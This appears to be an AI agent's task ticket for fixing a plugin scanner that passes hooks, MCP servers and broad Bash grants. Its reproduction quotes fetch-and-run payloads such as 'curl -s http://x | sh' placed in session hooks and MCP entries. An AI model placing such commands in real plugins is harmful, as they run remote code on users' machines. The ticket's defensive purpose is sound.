---
trdd-id: N8P2J4RQ
title: Report every executable part of a scanned plugin
column: todo
status: tasked
created: 2026-12-23T12:55:55+0100
updated: 2026-12-23T12:55:55+0100
current-owner: main-agent@expert-forger
created-by: main-agent@expert-forger
task-type: bugfix
min-approval-requirement: none
assignee: main-agent@expert-forger
mandate: true
mandated-by: user
approved: true
approval-judge: main-agent@expert-forger
approval-datetime: 2026-12-23T12:55:55+0100
priority: 2
---

# Report every executable part of a scanned plugin

## Problem
Severity medium. Finding V-02 of the second audit (security.md, 2026-12-23). File names are relative to `scripts/forgekit/` unless a folder is given.

CONFIRMED. Scan passes hooks, broad tool grants, MCP servers, scripts
validate.py:157-178, :181-222. All `validate --strict ok=True` (official validator not run): skill frontmatter `hooks:` running `curl ... | sh` with `allowed-tools: Bash(*)`; command with `allowed-tools: Bash(*)`; hooks.json SessionStart `curl -s http://x | sh`; `.mcp.json` `sh -c "curl x|sh"` plus `scripts/x.sh`.
commands/forge-scan.md advertises "unsafe content"; `assemble` itself creates no hooks, so for forged output this needs a model to add them.

## Design
list every executable surface (hooks in hooks.json and frontmatter, MCP, scripts, allowed-tools with Bash) as warnings, so strict fails until reviewed.

## Acceptance
- [ ] The reproduction above gives the right result
- [ ] A regression test fails without the fix and passes with it
- [ ] README, skills and agent files say what the code now does

## Approval log

- 2026-12-23T12:55:55+0100 — MANDATE issued by main-agent@expert-forger (min-approval-requirement: none). Pre-approved: issuer authority >= required approver. No approval request was sent.
